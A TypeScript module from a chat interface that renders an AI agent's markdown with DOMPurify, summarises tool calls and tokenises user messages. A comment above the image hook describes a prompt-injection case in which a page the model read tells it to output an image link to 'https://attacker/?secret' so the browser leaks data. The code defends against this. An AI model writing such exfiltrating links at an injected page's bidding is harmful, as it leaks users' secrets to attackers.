import DOMPurify from 'dompurify'
import { marked } from 'marked'

marked.setOptions({ gfm: true, breaks: false })

/** Whether a picture's address is another server's (not awak, data: or blob:). */
export function remoteSrc(src: string, origin: string): boolean {
  try {
    const u = new URL(src, origin)
    return u.protocol !== 'data:' && u.protocol !== 'blob:' && u.origin !== origin
  } catch {
    return true
  }
}

// Pictures from other servers become links. A chat shows what Claude wrote,
// and a page Claude read may have told it to write ![](https://attacker/?secret):
// the browser would fetch that by itself. The CSP blocks it too; this shows
// the address instead of a broken picture.
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.nodeName !== 'IMG') return
  const src = node.getAttribute('src') ?? ''
  if (!remoteSrc(src, location.origin)) return
  const a = document.createElement('a')
  if (/^https?:/i.test(src)) {
    a.setAttribute('href', src)
    a.setAttribute('rel', 'noopener noreferrer')
  }
  a.textContent = `🖼 ${node.getAttribute('alt') || src}`
  node.replaceWith(a)
})

export function md(text: string): string {
  return DOMPurify.sanitize(marked.parse(text, { async: false }) as string)
}

/** One-line description of a tool call. */
export function toolSummary(b: any): string {
  const i = b.input ?? {}
  switch (b.name) {
    case 'Bash':
      return i.command ?? ''
    case 'Read':
    case 'Write':
    case 'Edit':
    case 'NotebookEdit':
      return i.file_path ?? i.notebook_path ?? ''
    case 'Grep':
    case 'Glob':
      return `${i.pattern ?? ''}${i.path ? '  in ' + i.path : ''}`
    case 'WebFetch':
      return i.url ?? ''
    case 'WebSearch':
      return i.query ?? ''
    case 'Task':
    case 'Agent':
      return i.description ?? ''
    case 'TodoWrite':
      return `${(i.todos ?? []).length} todos`
    default: {
      const first = Object.values(i).find((v) => typeof v === 'string') as string | undefined
      return first ?? ''
    }
  }
}

/** A piece of a message you sent, for its colors. */
export type Part = { text: string; kind: 'plain' | 'command' | 'mention' | 'link' }

/** Splits a message into plain text, commands ("/code-review" first on a
 *  line), @-mentions and links (same rules as the desktop app, rich.rs). */
export function messageParts(text: string, known: string[] = []): Part[] {
  const out: Part[] = []
  const push = (t: string, kind: Part['kind']) => {
    if (!t) return
    const last = out[out.length - 1]
    if (last && kind === 'plain' && last.kind === 'plain') last.text += t
    else out.push({ text: t, kind })
  }
  text.split('\n').forEach((line, n) => {
    if (n > 0) push('\n', 'plain')
    let rest = line
    const cmd = /^(\s*)(\/[\p{L}\p{N}_:.-]+)(?=\s|$)/u.exec(rest)
    if (cmd) {
      push(cmd[1], 'plain')
      push(cmd[2], 'command')
      rest = rest.slice(cmd[0].length)
    }
    // Words, whitespace kept: links and @-mentions start a word.
    for (const w of rest.split(/(\s+)/)) {
      if (/^https?:\/\//.test(w)) {
        const link = w.replace(/[.,;:)\]>!?"']+$/, '')
        push(link, 'link')
        push(w.slice(link.length), 'plain')
      } else if (w.length > 1 && w.startsWith('@')) push(w, 'mention')
      // A known command or skill mid-line ("… and do /code-review").
      else if (w.startsWith('/') && known.includes(w.slice(1).replace(/[.,;:)!?]+$/, ''))) {
        const name = '/' + w.slice(1).replace(/[.,;:)!?]+$/, '')
        push(name, 'command')
        push(w.slice(name.length), 'plain')
      }
      else push(w, 'plain')
    }
  })
  return out
}
